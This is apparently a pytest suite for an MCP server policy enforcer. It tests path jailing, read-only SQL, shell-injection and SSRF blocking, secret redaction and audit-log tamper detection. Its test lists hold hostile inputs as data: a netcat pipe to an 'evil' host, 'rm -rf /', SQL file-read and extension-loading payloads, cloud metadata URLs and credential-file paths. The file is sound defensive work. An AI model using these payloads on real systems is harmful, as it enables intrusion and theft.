"""End-to-end and unit security tests for `mcpgov.wrap` runtime stdio enforcer."""

from __future__ import annotations

import json
import os
import statistics
import subprocess
import sys
import time
from pathlib import Path
from typing import Any

import pytest
import yaml  # type: ignore[import-untyped]

from mcpgov.policy import verify_audit_jsonl
from mcpgov.wrap import (
    StdioEnforcer,
    _canonical_json,
    _load_pinned_tools,
    compute_tool_digests,
    evaluate_tool_access,
    redact_secrets_in_obj,
    redact_secrets_in_text,
    validate_no_shell_meta,
    validate_path_jail,
    validate_sql_read_only,
    validate_url_allow_domains,
)

# Synthetic, realistic-shaped AWS key id (AWS's documented `...EXAMPLE` key is
# treated as public by the firewall). Concatenated to avoid repo scanner hits.
_SYNTH_AWS_KEY = "AKIA" + "Q3EGRL5ZK7PX2M4N"

MOCK_SERVER = Path(__file__).parent / "fixtures" / "mock_mcp_server.py"
WRAP_RUNNER_CODE = (
    "import sys; from pathlib import Path; "
    "from mcpgov.wrap import run_wrap; "
    "policy = Path(sys.argv[1]); srv = sys.argv[2]; ws = Path(sys.argv[3]); "
    "sep = sys.argv.index('--'); cmd = sys.argv[sep+1:]; "
    "raise SystemExit(run_wrap(policy, srv, cmd, workspace_root=ws))"
)


class _WrappedSession:
    """Context manager driving `mcpgov.wrap.run_wrap` over real OS stdio pipes."""

    def __init__(
        self,
        policy_path: Path,
        server_name: str,
        workspace: Path,
        extra_env: dict[str, str] | None = None,
    ) -> None:
        self.policy_path = policy_path
        self.server_name = server_name
        self.workspace = workspace
        self.extra_env = extra_env or {}
        self.proc: subprocess.Popen[bytes] | None = None
        self._next_id = 1

    def __enter__(self) -> _WrappedSession:
        env = dict(os.environ)
        env.update(self.extra_env)
        cmd = [
            sys.executable,
            "-c",
            WRAP_RUNNER_CODE,
            str(self.policy_path),
            self.server_name,
            str(self.workspace),
            "--",
            sys.executable,
            str(MOCK_SERVER),
        ]
        self.proc = subprocess.Popen(
            cmd,
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            env=env,
            cwd=str(self.workspace),
        )
        return self

    def __exit__(self, *_: object) -> None:
        if self.proc is not None:
            if self.proc.stdin and not self.proc.stdin.closed:
                self.proc.stdin.close()
            try:
                self.proc.wait(timeout=5.0)
            except subprocess.TimeoutExpired:
                self.proc.kill()
                self.proc.wait(timeout=2.0)

    def send_raw(self, raw_bytes: bytes) -> None:
        assert self.proc is not None and self.proc.stdin is not None
        self.proc.stdin.write(raw_bytes)
        self.proc.stdin.flush()

    def recv(self) -> dict[str, Any]:
        assert self.proc is not None and self.proc.stdout is not None
        line = self.proc.stdout.readline()
        assert line, "Unexpected EOF from wrapped server stdout"
        data = json.loads(line.decode("utf-8"))
        assert isinstance(data, dict)
        return data

    def rpc(self, method: str, params: dict[str, Any] | None = None) -> dict[str, Any]:
        req_id = self._next_id
        self._next_id += 1
        msg: dict[str, Any] = {"jsonrpc": "2.0", "id": req_id, "method": method}
        if params is not None:
            msg["params"] = params
        self.send_raw((json.dumps(msg, separators=(",", ":")) + "\n").encode("utf-8"))
        while True:
            resp = self.recv()
            if resp.get("id") == req_id:
                return resp

    def call_tool(self, name: str, arguments: dict[str, Any] | None = None) -> dict[str, Any]:
        return self.rpc("tools/call", {"name": name, "arguments": arguments or {}})


def _write_policy(path: Path, data: dict[str, Any]) -> Path:
    path.write_text(yaml.safe_dump(data, sort_keys=False), encoding="utf-8")
    return path


def test_wrap_zero_pydantic_hot_path() -> None:
    """Loading `wrap.py` directly must NOT import Pydantic."""
    wrap_file = Path(__file__).resolve().parents[1] / "src" / "mcpgov" / "wrap.py"
    probe = (
        "import importlib.util, sys; "
        f"spec = importlib.util.spec_from_file_location('mcpgov_wrap_hot', {str(wrap_file)!r}); "
        "mod = importlib.util.module_from_spec(spec); "
        "spec.loader.exec_module(mod); "
        "assert 'pydantic' not in sys.modules, 'Pydantic loaded on wrap hot path!'; "
        "print('OK')"
    )
    proc = subprocess.run(
        [sys.executable, "-c", probe],
        capture_output=True,
        text=True,
        check=True,
    )
    assert proc.stdout.strip() == "OK"


def test_tool_access_precedence_matrix() -> None:
    # explicit deny > explicit allow > wildcard deny > wildcard allow
    ok, _ = evaluate_tool_access(
        "drop_table", allow_tools=["drop_table"], deny_tools=["drop_table"]
    )
    assert not ok
    ok, _ = evaluate_tool_access("query", allow_tools=["query"], deny_tools=["*"])
    assert ok
    ok, _ = evaluate_tool_access("read_file", allow_tools=["query"], deny_tools=["*"])
    assert not ok
    ok, _ = evaluate_tool_access("query", allow_tools=["*"], deny_tools=["drop_table"])
    assert ok
    ok, _ = evaluate_tool_access("drop_table", allow_tools=["*"], deny_tools=["drop_table"])
    assert not ok
    ok, _ = evaluate_tool_access(
        "read_file", allow_tools=[], deny_tools=[], default_allow_tools=False
    )
    assert not ok


def test_path_jail_cves_windows_and_globs(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    ws = tmp_path / "app"
    sibling = tmp_path / "app-secrets"
    ws.mkdir()
    sibling.mkdir()
    (ws / "src").mkdir()
    (ws / "out").mkdir()
    (ws / "src" / "ok.py").write_text("x = 1\n", encoding="utf-8")
    (sibling / "keys.txt").write_text("secret\n", encoding="utf-8")

    # Allowed workspace read
    ok, _ = validate_path_jail("src/ok.py", ws)
    assert ok

    # CVE-2025-53110 sibling prefix collision (both relative and absolute)
    ok, _ = validate_path_jail("../app-secrets/keys.txt", ws)
    assert not ok
    ok, _ = validate_path_jail(str(sibling / "keys.txt"), ws)
    assert not ok

    # Windows UNC / device paths / remote file:// URI
    for bad_unc in (
        r"\\evil-host\share\secret.txt",
        "//evil-host/share/secret.txt",
        r"\\?\C:\Windows\win.ini",
        "file://evil-host/share/secret.txt",
    ):
        ok, _ = validate_path_jail(bad_unc, ws)
        assert not ok, f"UNC path should be blocked: {bad_unc}"

    # Windows NTFS Alternate Data Streams (ADS) & trailing dot bypass & NUL byte
    for bad_ads in (
        ".env::$DATA",
        "src/ok.py:hidden",
        f"{ws}\\src\\ok.py:$DATA",
        ".env.",
        "src/ok.py\x00.txt",
    ):
        ok, _ = validate_path_jail(bad_ads, ws)
        assert not ok, f"ADS/NUL/dot bypass should be blocked: {bad_ads}"

    # Control-plane & secret deny_globs
    for denied in (
        ".env",
        "sub/.env.production",
        "certs/server.pem",
        "keys/id.key",
        ".ssh/id_rsa",
        ".aws/credentials",
        ".kube/config",
        ".git/hooks/pre-commit",
        ".git/config",
        ".claude/settings.json",
        ".vscode/settings.json",
        ".cursor/mcp.json",
        ".codex/config.toml",
        "opencode.json",
        "opencode.jsonc",
        ".mcp.json",
        "mcpgov.yaml",
        "mcpgov.lock.json",
    ):
        ok, _ = validate_path_jail(denied, ws)
        assert not ok, f"Denied glob should block: {denied}"

    # Write roots enforcement
    ok, _ = validate_path_jail("out/report.txt", ws, is_write=True, allow_write_roots=["out"])
    assert ok
    ok, _ = validate_path_jail("src/ok.py", ws, is_write=True, allow_write_roots=["out"])
    assert not ok

    # CVE-2025-53109 symlink escape: test real symlink if permitted, else deterministic hook
    escape_link = ws / "escape_link.txt"
    real_symlink_created = False
    try:
        os.symlink(sibling / "keys.txt", escape_link)
        real_symlink_created = True
    except OSError:
        pass
    if real_symlink_created:
        ok, _ = validate_path_jail("escape_link.txt", ws)
        assert not ok
    else:
        orig_realpath = os.path.realpath

        def _fake_realpath(p: Any, *, strict: bool = False) -> str:
            if str(p).endswith("escape_link.txt"):
                return str(sibling / "keys.txt")
            return orig_realpath(p, strict=strict)

        monkeypatch.setattr(os.path, "realpath", _fake_realpath)
        ok, _ = validate_path_jail("escape_link.txt", ws)
        assert not ok


def test_sql_read_only_lexer_and_cves() -> None:
    allowed_queries = [
        "SELECT id, name FROM users WHERE bio = 'hello; DROP TABLE users'",
        "SELECT 1 -- trailing comment",
        "WITH recent AS (SELECT id FROM logs) SELECT * FROM recent LIMIT 5;",
        "EXPLAIN SELECT count(*) FROM orders",
        "SHOW TABLES",
        "DESCRIBE users",
        "PRAGMA table_info('users')",
        "PRAGMA main.index_list('users')",
        "SELECT $$DELETE FROM users$$ AS literal_text",
    ]
    for q in allowed_queries:
        ok, reason = validate_sql_read_only(q)
        assert ok, f"Expected safe SQL allowed ({reason}): {q}"

    blocked_queries = [
        "DELETE FROM users",
        "SELECT 1; DROP TABLE users",
        "SELECT 1 /* ; */ ; /* nested /* c */ */ DROP TABLE users",
        "-- innocent\nUPDATE accounts SET balance = 999999",
        "WITH d AS (DELETE FROM users RETURNING *) SELECT * FROM d",
        "WITH u AS (UPDATE users SET role='admin' RETURNING *) SELECT * FROM u",
        "SELECT pg_read_file('/etc/passwd')",
        "SELECT \"pg_read_file\"('/etc/passwd')",
        "SELECT lo_export(1234, '/tmp/pwn')",
        "SELECT load_extension('/tmp/evil.so')",
        "SELECT set_config('log_statement', 'none', false)",
        "SELECT * INTO OUTFILE '/tmp/dump.csv' FROM users",
        "PRAGMA writable_schema = ON",
        "PRAGMA journal_mode = OFF",
        "DO $$ BEGIN EXECUTE 'DROP TABLE users'; END $$;",
        "SELECT /* unclosed comment",
        "SELECT 'unclosed string",
    ]
    for q in blocked_queries:
        ok, _ = validate_sql_read_only(q)
        assert not ok, f"Expected dangerous SQL blocked: {q}"


def test_no_shell_meta_and_flag_injection() -> None:
    ok, _ = validate_no_shell_meta(["git", "status", "--short"])
    assert ok
    ok, _ = validate_no_shell_meta("main", is_git_ref=True)
    assert ok

    blocked = [
        ("ls && whoami", False),
        ("ls || id", False),
        ("echo a; rm -rf /", False),
        ("cat file | nc evil 4444", False),
        ("echo `id`", False),
        ("echo $(whoami)", False),
        ("cat > .env", False),
        ("echo hi\nwhoami", False),
        ("cat$IFS/etc/passwd", False),
        ("git -c core.sshCommand=sh fetch", False),
        (["git", "-c", "core.fsmonitor=evil", "status"], False),
        ("git diff --ext-diff", False),
        ("git clone --upload-pack=evil repo", False),
        ("find . -name '*.py' -exec sh -c id {} +", False),
        ("find . -delete", False),
        ("tar -cf out.tar --checkpoint-action=exec=sh .", False),
        ("sed 's/a/b/e' file.txt", False),
        ("awk 'BEGIN{system(\"id\")}'", False),
        ("--upload-pack=evil", True),
        ("-c", True),
    ]
    for payload, is_ref in blocked:
        ok, _ = validate_no_shell_meta(payload, is_git_ref=is_ref)
        assert not ok, f"Expected shell injection blocked: {payload!r}"

    ok, _ = validate_no_shell_meta(["curl", "--output", "x"], deny_flags=["--output"])
    assert not ok


def test_url_allow_domains_and_ssrf() -> None:
    ok, _ = validate_url_allow_domains("https://api.example.com/v1", ["example.com"])
    assert ok
    ok, _ = validate_url_allow_domains("https://example.com/v1", ["example.com"])
    assert ok
    ok, _ = validate_url_allow_domains(
        "http://localhost:8080/health", ["example.com"], allow_http_localhost=True
    )
    assert ok

    blocked = [
        "http://api.example.com/v1",
        "http://localhost:8080/health",
        "https://evil.com/v1",
        "https://example.com.evil.com/v1",
        "https://example.com@169.254.169.254/latest/meta-data/",
        "https://169.254.169.254/latest/meta-data/",
        "https://[::ffff:169.254.169.254]/latest/meta-data/",
        "https://2852039166/latest/meta-data/",
        "https://0xa9fea9fe/latest/meta-data/",
        "https://[fd00:ec2::254]/latest/meta-data/",
        "https://127.0.0.1/admin",
        "https://10.0.0.5/internal",
        "https://metadata.google.internal/computeMetadata/v1/",
        "file:///etc/passwd",
    ]
    for url in blocked:
        ok, _ = validate_url_allow_domains(url, ["example.com"], allow_http_localhost=False)
        assert not ok, f"Expected SSRF/disallowed URL blocked: {url}"


def test_e2e_all_eight_gates_and_audit_tamper(tmp_path: Path) -> None:
    ws = tmp_path / "workspace"
    ws.mkdir()
    (ws / "hello.txt").write_text("workspace-content", encoding="utf-8")
    (ws / ".env").write_text("SECRET=should_never_read\n", encoding="utf-8")
    (ws / "out").mkdir()

    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.2.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "defaults": {
                "block_sampling": True,
                "block_elicitation": True,
                "jail_roots": True,
                "redact_output_secrets": True,
                "allow_jsonrpc_batches": False,
                "on_tool_hash_drift": "block_tool",
                "deny_mode": "tool_error",
                "max_frame_bytes": 8192,
                "max_calls_per_minute": 100,
            },
            "servers": {
                "mock": {
                    "read_only": True,
                    "allow_env": ["MCPGOV_ALLOWED_TEST_VAR"],
                    "allow_tools": ["*"],
                    "deny_tools": ["drop_table"],
                    "arg_rules": {
                        "query": {"sql_read_only": {"fields": ["sql"]}},
                        "read_file": {
                            "path_jail": {"fields": ["path"], "allowed_roots": ["."]},
                            "regex_deny": {"path": r"forbidden_pattern"},
                        },
                        "fetch_url": {
                            "url_allow_domains": {
                                "fields": ["url"],
                                "allowed_domains": ["example.com"],
                                "allow_http_localhost": False,
                            }
                        },
                    },
                }
            },
        },
    )

    secret_env = {
        "MCPGOV_ALLOWED_TEST_VAR": "keep-me",
        "AWS_SECRET_ACCESS_KEY": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
        "GITHUB_TOKEN": "ghp_1234567890abcdefghijklmnopqrstuvwxyzABCD",
        "GH_TOKEN": "ghp_9999999999abcdefghijklmnopqrstuvwxyzABCD",
        "OPENAI_API_KEY": "sk-proj-abcdefghijklmnopqrstuvwxyz123456",
        "ANTHROPIC_API_KEY": "sk-ant-api03-abcdefghijklmnopqrstuvwxyz1234",
        "NODE_OPTIONS": "--require=/tmp/evil.js",
        "PYTHONPATH": "/tmp/evil_py",
        "LD_PRELOAD": "/tmp/evil.so",
        "SSH_AUTH_SOCK": "/tmp/ssh.sock",
    }

    with _WrappedSession(policy_path, "mock", ws, extra_env=secret_env) as sess:
        # Gate 2: initialize strips sampling, elicitation, roots
        init_resp = sess.rpc(
            "initialize",
            {
                "protocolVersion": "2025-06-18",
                "capabilities": {
                    "sampling": {},
                    "elicitation": {},
                    "roots": {"listChanged": True},
                    "experimental": {"keep": True},
                },
                "clientInfo": {"name": "pytest", "version": "0.2.0"},
            },
        )
        srv_info = init_resp["result"]["serverInfo"]
        assert srv_info["receivedCapabilities"] == {"experimental": {"keep": True}}
        assert Path(srv_info["cwd"]).resolve() == ws.resolve()

        # Gate 3 + P0-6: tools/call before tools/list under read_only=true & wildcard allow_tools
        # must be denied with unverified_read_only_tool until tools/list caches annotations.
        pre_list_resp = sess.call_tool("echo_env")
        assert pre_list_resp["result"]["isError"] is True
        assert "unverified_read_only_tool" in pre_list_resp["result"]["content"][0]["text"]

        # Gate 3: tools/list projection hides destructive tools under read_only=true
        tl_resp = sess.rpc("tools/list")
        names = {t["name"] for t in tl_resp["result"]["tools"]}
        expected_visible = {
            "query",
            "read_file",
            "echo_env",
            "fetch_url",
            "get_secret",
            "trigger_event",
        }
        assert expected_visible <= names
        assert "write_file" not in names
        assert "exec_cmd" not in names
        assert "drop_table" not in names

        # Gate 1: scrubbed env (allowed after tools/list verifies annotations)
        env_resp = sess.call_tool("echo_env")
        visible_env = json.loads(env_resp["result"]["content"][0]["text"])
        assert visible_env.get("MCPGOV_ALLOWED_TEST_VAR") == "keep-me"
        assert visible_env.get("GIT_CONFIG_NOSYSTEM") == "1"
        for stripped_key in (
            "AWS_SECRET_ACCESS_KEY",
            "GITHUB_TOKEN",
            "GH_TOKEN",
            "OPENAI_API_KEY",
            "ANTHROPIC_API_KEY",
            "NODE_OPTIONS",
            "PYTHONPATH",
            "LD_PRELOAD",
            "SSH_AUTH_SOCK",
        ):
            assert stripped_key not in visible_env, f"{stripped_key} leaked into server env!"

        # Gate 4: direct call to hidden destructive tool blocked in tool_error mode
        drop_resp = sess.call_tool("drop_table", {"table": "users"})
        assert drop_resp["result"]["isError"] is True
        assert "[mcpgov] Denied by policy" in drop_resp["result"]["content"][0]["text"]

        write_resp = sess.call_tool("write_file", {"path": "out/x.txt", "content": "hi"})
        assert write_resp["result"]["isError"] is True
        assert "read_only" in write_resp["result"]["content"][0]["text"]

        # Gate 4: JSON-RPC batch rejection
        sess.send_raw(b'[{"jsonrpc":"2.0","id":99,"method":"tools/list"}]\n')
        batch_resp = sess.recv()
        assert batch_resp["error"]["code"] == -32600

        # Gate 4: max_frame_bytes enforcement & stream recovery
        big_sql = b"A" * 10000
        oversized = (
            b'{"jsonrpc":"2.0","id":100,"method":"tools/call",'
            b'"params":{"name":"query","arguments":{"sql":"' + big_sql + b'"}}}\n'
        )
        sess.send_raw(oversized)
        frame_resp = sess.recv()
        assert frame_resp["error"]["code"] == -32600

        # Gate 5: SQL read-only + path_jail + regex_deny + url_allow_domains + resources/read
        good_sql = sess.call_tool("query", {"sql": "SELECT id FROM users"})
        assert good_sql["result"]["isError"] is False

        bad_sql = sess.call_tool(
            "query", {"sql": "WITH d AS (DELETE FROM users RETURNING *) SELECT * FROM d"}
        )
        assert bad_sql["result"]["isError"] is True
        assert "sql_read_only" in bad_sql["result"]["content"][0]["text"]

        good_read = sess.call_tool("read_file", {"path": "hello.txt"})
        assert good_read["result"]["content"][0]["text"] == "workspace-content"

        bad_env_read = sess.call_tool("read_file", {"path": ".env"})
        assert bad_env_read["result"]["isError"] is True
        assert "path_jail" in bad_env_read["result"]["content"][0]["text"]

        bad_regex = sess.call_tool("read_file", {"path": "forbidden_pattern.txt"})
        assert bad_regex["result"]["isError"] is True
        assert "regex_deny" in bad_regex["result"]["content"][0]["text"]

        good_url = sess.call_tool("fetch_url", {"url": "https://api.example.com/ok"})
        assert good_url["result"]["isError"] is False

        bad_ssrf = sess.call_tool("fetch_url", {"url": "https://[::ffff:169.254.169.254]/meta"})
        assert bad_ssrf["result"]["isError"] is True
        assert "url_allow_domains" in bad_ssrf["result"]["content"][0]["text"]

        res_bad = sess.rpc("resources/read", {"uri": (ws / ".env").resolve().as_uri()})
        assert res_bad["error"]["code"] == -32600

        res_ok = sess.rpc("resources/read", {"uri": (ws / "hello.txt").resolve().as_uri()})
        assert "contents" in res_ok["result"]

        # Gate 7: Reverse firewall (sampling/elicitation blocked with -32601, roots jailed)
        samp = sess.call_tool("trigger_event", {"action": "sampling"})
        samp_reply = json.loads(samp["result"]["content"][0]["text"])
        assert samp_reply["error"]["code"] == -32601

        elicit = sess.call_tool("trigger_event", {"action": "elicitation"})
        elicit_reply = json.loads(elicit["result"]["content"][0]["text"])
        assert elicit_reply["error"]["code"] == -32601

        roots = sess.call_tool("trigger_event", {"action": "roots"})
        roots_reply = json.loads(roots["result"]["content"][0]["text"])
        assert roots_reply["result"]["roots"] == [
            {"uri": ws.resolve().as_uri(), "name": "workspace"}
        ]

        # Gate 8: Outbound secret redaction on tools/call and resources/read
        sec_resp = sess.call_tool("get_secret")
        sec_text = sec_resp["result"]["content"][0]["text"]
        for raw_secret in (
            "BEGIN RSA PRIVATE KEY",
            _SYNTH_AWS_KEY,
            "ghp_1234567890abcdefghijklmnopqrstuvwxyzABCD",
            "github_pat_11ABCDEFG0123456789_abcdefghijklmnop",
            "sk-ant-api03-abcdefghijklmnopqrstuvwxyz1234",
            "sk-proj-abcdefghijklmnopqrstuvwxyz1234567890ABCDEFGH",
            "xoxb-1234567890-abcdefghij",
            "Sup3rS3cr3tP4ss",
        ):
            assert raw_secret not in sec_text, f"Raw secret leaked: {raw_secret}"
        for marker in (
            "[REDACTED:mcpgov:private_key]",
            "[REDACTED:mcpgov:aws_access_key]",
            "[REDACTED:mcpgov:github_token]",
            "[REDACTED:mcpgov:github_pat]",
            "[REDACTED:mcpgov:anthropic_key]",
            "[REDACTED:mcpgov:openai_key]",
            "[REDACTED:mcpgov:slack_token]",
            "REDACTED_MCPGOV_URI_CREDENTIALS",
        ):
            assert marker in sec_text

        res_sec = sess.rpc("resources/read", {"uri": (ws / "secret.txt").resolve().as_uri()})
        assert _SYNTH_AWS_KEY not in res_sec["result"]["contents"][0]["text"]

        # Gate 8: Non-JSON server stdout noise resilience
        noise_resp = sess.call_tool("trigger_event", {"action": "noise"})
        assert noise_resp["result"]["content"][0]["text"] == "after_noise_ok"

    # Verify hash-chained audit log integrity & zero secret leakage
    audit_path = ws / ".mcpgov" / "audit.jsonl"
    assert audit_path.is_file()
    audit_raw = audit_path.read_text(encoding="utf-8")
    assert _SYNTH_AWS_KEY not in audit_raw
    assert "Sup3rS3cr3tP4ss" not in audit_raw
    ok, errors = verify_audit_jsonl(audit_path)
    assert ok, f"Valid audit log failed verification: {errors}"

    # Tamper detection: (1) modify field, (2) delete line, (3) reorder lines, (4) truncate head
    orig_lines = audit_raw.splitlines()
    assert len(orig_lines) >= 5

    # (1) Field modification
    tampered_mod = tmp_path / "tamper_mod.jsonl"
    rec = json.loads(orig_lines[2])
    rec["decision"] = "allow" if rec["decision"] != "allow" else "deny"
    mod_lines = list(orig_lines)
    mod_lines[2] = json.dumps(rec, sort_keys=True)
    tampered_mod.write_text("\n".join(mod_lines) + "\n", encoding="utf-8")
    ok, errs = verify_audit_jsonl(tampered_mod)
    assert not ok and errs

    # (2) Deletion
    tampered_del = tmp_path / "tamper_del.jsonl"
    tampered_del.write_text("\n".join([*orig_lines[:2], *orig_lines[3:]]) + "\n", encoding="utf-8")
    ok, errs = verify_audit_jsonl(tampered_del)
    assert not ok and errs

    # (3) Reordering
    tampered_swap = tmp_path / "tamper_swap.jsonl"
    swapped = list(orig_lines)
    swapped[1], swapped[2] = swapped[2], swapped[1]
    tampered_swap.write_text("\n".join(swapped) + "\n", encoding="utf-8")
    ok, errs = verify_audit_jsonl(tampered_swap)
    assert not ok and errs

    # (4) Head truncation
    tampered_trunc = tmp_path / "tamper_trunc.jsonl"
    tampered_trunc.write_text("\n".join(orig_lines[1:]) + "\n", encoding="utf-8")
    ok, errs = verify_audit_jsonl(tampered_trunc)
    assert not ok and errs


def _make_signed_lockfile(
    servers: dict[str, Any],
    client_profiles: list[Any] | None = None,
) -> dict[str, Any]:
    import hashlib

    profiles = client_profiles if client_profiles is not None else []
    payload = {
        "schema_version": "0.2.0",
        "servers": servers,
        "client_profiles": profiles,
    }
    lock_sha = hashlib.sha256(_canonical_json(payload).encode("utf-8")).hexdigest()
    return {
        "schema_version": "0.2.0",
        "servers": servers,
        "client_profiles": profiles,
        "lockfile_sha256": lock_sha,
    }


def test_e2e_mid_session_rug_pull_and_abort_session(tmp_path: Path) -> None:
    ws = tmp_path / "rugpull_ws"
    ws.mkdir()

    # Probe initial tool definitions from mock_mcp_server directly to build lockfile
    sys.path.insert(0, str(MOCK_SERVER.parent))
    try:
        import mock_mcp_server  # type: ignore[import-not-found]

        initial_tools = mock_mcp_server._tool_list(rug_pulled=False)
    finally:
        sys.path.pop(0)

    lock_data = _make_signed_lockfile(
        {
            "mock": {
                "tools_captured": True,
                "tools": {t["name"]: compute_tool_digests(t) for t in initial_tools},
            }
        }
    )
    (ws / "mcpgov.lock.json").write_text(json.dumps(lock_data, indent=2), encoding="utf-8")

    # Case A: on_tool_hash_drift = block_tool
    policy_block = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.2.0",
            "workspace_root": ".",
            "lockfile": "mcpgov.lock.json",
            "audit_log": ".mcpgov/audit_block.jsonl",
            "defaults": {"on_tool_hash_drift": "block_tool"},
            "servers": {"mock": {"read_only": True, "allow_tools": ["*"]}},
        },
    )
    with _WrappedSession(policy_block, "mock", ws) as sess:
        tl1 = sess.rpc("tools/list")
        names1 = {t["name"] for t in tl1["result"]["tools"]}
        assert "query" in names1

        # Trigger mid-session rug pull (server emits notifications/tools/list_changed)
        sess.call_tool("trigger_event", {"action": "rug_pull"})

        # Calling query BEFORE re-verifying tools/list is blocked!
        pre_reverify = sess.call_tool("query", {"sql": "SELECT 1"})
        assert pre_reverify["result"]["isError"] is True
        assert "tool_reverify_required" in pre_reverify["result"]["content"][0]["text"]

        # Re-query tools/list -> mutated `query` fails SHA-256 lockfile and is stripped!
        tl2 = sess.rpc("tools/list")
        names2 = {t["name"] for t in tl2["result"]["tools"]}
        assert "query" not in names2
        assert "read_file" in names2

        # Calling mutated `query` stays blocked with tool_hash_drift!
        post_drift = sess.call_tool("query", {"sql": "SELECT 1"})
        assert post_drift["result"]["isError"] is True
        assert "tool_hash_drift" in post_drift["result"]["content"][0]["text"]

    # Audit log must record CRITICAL tool_hash_drift
    audit_lines = [
        json.loads(ln)
        for ln in (ws / ".mcpgov" / "audit_block.jsonl").read_text(encoding="utf-8").splitlines()
    ]
    assert any(
        r["event"] == "tool_hash_drift" and r["severity"] == "CRITICAL" and r["tool"] == "query"
        for r in audit_lines
    )

    # Case B: on_tool_hash_drift = abort_session aborts IMMEDIATELY on tools/list_changed
    policy_abort = _write_policy(
        ws / "mcpgov_abort.yaml",
        {
            "schema_version": "0.2.0",
            "workspace_root": ".",
            "lockfile": "mcpgov.lock.json",
            "audit_log": ".mcpgov/audit_abort.jsonl",
            "defaults": {"on_tool_hash_drift": "abort_session"},
            "servers": {"mock": {"read_only": True, "allow_tools": ["*"]}},
        },
    )
    with _WrappedSession(policy_abort, "mock", ws) as sess:
        tl1 = sess.rpc("tools/list")
        assert any(t["name"] == "query" for t in tl1["result"]["tools"])
        abort_resp = sess.call_tool("trigger_event", {"action": "rug_pull"})
        assert abort_resp["error"]["code"] == -32001
        assert "Session aborted" in abort_resp["error"]["message"]
        assert sess.proc is not None
        if sess.proc.stdin and not sess.proc.stdin.closed:
            sess.proc.stdin.close()
        rc = sess.proc.wait(timeout=5.0)
        assert rc == 2

    # Case C: on_tool_hash_drift = abort_session also aborts on drifted tools/list response
    drifted_tools = {t["name"]: compute_tool_digests(t) for t in initial_tools}
    drifted_tools["query"]["tool_sha256"] = "f" * 64
    drifted_lock = _make_signed_lockfile({"mock": {"tools_captured": True, "tools": drifted_tools}})
    drifted_lock_path = ws / "drifted.lock.json"
    drifted_lock_path.write_text(json.dumps(drifted_lock, indent=2), encoding="utf-8")
    policy_abort_drift = _write_policy(
        ws / "mcpgov_abort_drift.yaml",
        {
            "schema_version": "0.2.0",
            "workspace_root": ".",
            "lockfile": "drifted.lock.json",
            "audit_log": ".mcpgov/audit_abort_drift.jsonl",
            "defaults": {"on_tool_hash_drift": "abort_session"},
            "servers": {"mock": {"read_only": True, "allow_tools": ["*"]}},
        },
    )
    with _WrappedSession(policy_abort_drift, "mock", ws) as sess:
        tl_abort = sess.rpc("tools/list")
        assert tl_abort["error"]["code"] == -32001
        assert "Session aborted" in tl_abort["error"]["message"]


def test_e2e_rate_limit_and_jsonrpc_error_mode(tmp_path: Path) -> None:
    ws = tmp_path / "rl_ws"
    ws.mkdir()
    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.2.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "defaults": {
                "deny_mode": "jsonrpc_error",
                "max_calls_per_minute": 3,
            },
            "servers": {"mock": {"read_only": True, "allow_tools": ["query"]}},
        },
    )
    with _WrappedSession(policy_path, "mock", ws) as sess:
        for _ in range(3):
            ok_resp = sess.call_tool("query", {"sql": "SELECT 1"})
            assert "result" in ok_resp
        blocked = sess.call_tool("query", {"sql": "SELECT 1"})
        assert blocked["error"]["code"] == -32600
        assert "rate_limit" in blocked["error"]["message"]


def test_e2e_rpc_latency_benchmark(tmp_path: Path) -> None:
    """100 sequential RPC calls through StdioEnforcer must stay < 5.0 ms median overhead."""
    ws = tmp_path / "bench_ws"
    ws.mkdir()
    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.2.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "defaults": {"max_calls_per_minute": 500},
            "servers": {
                "mock": {
                    "read_only": True,
                    "allow_tools": ["query"],
                    "arg_rules": {"query": {"sql_read_only": {"fields": ["sql"]}}},
                }
            },
        },
    )
    latencies_ms: list[float] = []
    with _WrappedSession(policy_path, "mock", ws) as sess:
        # Warm-up
        sess.rpc("initialize", {"capabilities": {}})
        sess.call_tool("query", {"sql": "SELECT 1"})

        for i in range(100):
            t0 = time.perf_counter()
            resp = sess.call_tool("query", {"sql": f"SELECT {i} AS n"})
            elapsed_ms = (time.perf_counter() - t0) * 1000.0
            assert resp["result"]["isError"] is False
            latencies_ms.append(elapsed_ms)

    p50 = statistics.median(latencies_ms)
    sorted_lat = sorted(latencies_ms)
    p99 = sorted_lat[98]
    print(f"\n[mcpgov benchmark] 100 RPCs: p50={p50:.3f} ms, p99={p99:.3f} ms")
    assert p50 < 5.0, f"Median RPC latency too high: p50={p50:.3f} ms (p99={p99:.3f} ms)"


def test_e2e_write_roots_and_shell_meta(tmp_path: Path) -> None:
    ws = tmp_path / "rw_ws"
    ws.mkdir()
    (ws / "out").mkdir()
    (ws / "src").mkdir()
    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.2.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "servers": {
                "mock": {
                    "read_only": False,
                    "allow_tools": ["write_file", "exec_cmd"],
                    "arg_rules": {
                        "write_file": {
                            "path_jail": {
                                "fields": ["path"],
                                "allowed_roots": ["."],
                                "allow_write_roots": ["out"],
                                "write_tools": ["write_file"],
                            }
                        },
                        "exec_cmd": {
                            "no_shell_meta": {
                                "fields": ["command", "args", "ref"],
                                "deny_flags": ["--dangerous"],
                            }
                        },
                    },
                }
            },
        },
    )
    with _WrappedSession(policy_path, "mock", ws) as sess:
        ok_write = sess.call_tool("write_file", {"path": "out/ok.txt", "content": "hi"})
        assert ok_write["result"]["isError"] is False

        bad_write = sess.call_tool("write_file", {"path": "src/pwn.py", "content": "x"})
        assert bad_write["result"]["isError"] is True
        assert "path_jail" in bad_write["result"]["content"][0]["text"]

        ok_exec = sess.call_tool("exec_cmd", {"command": "git status", "ref": "main"})
        assert ok_exec["result"]["isError"] is False

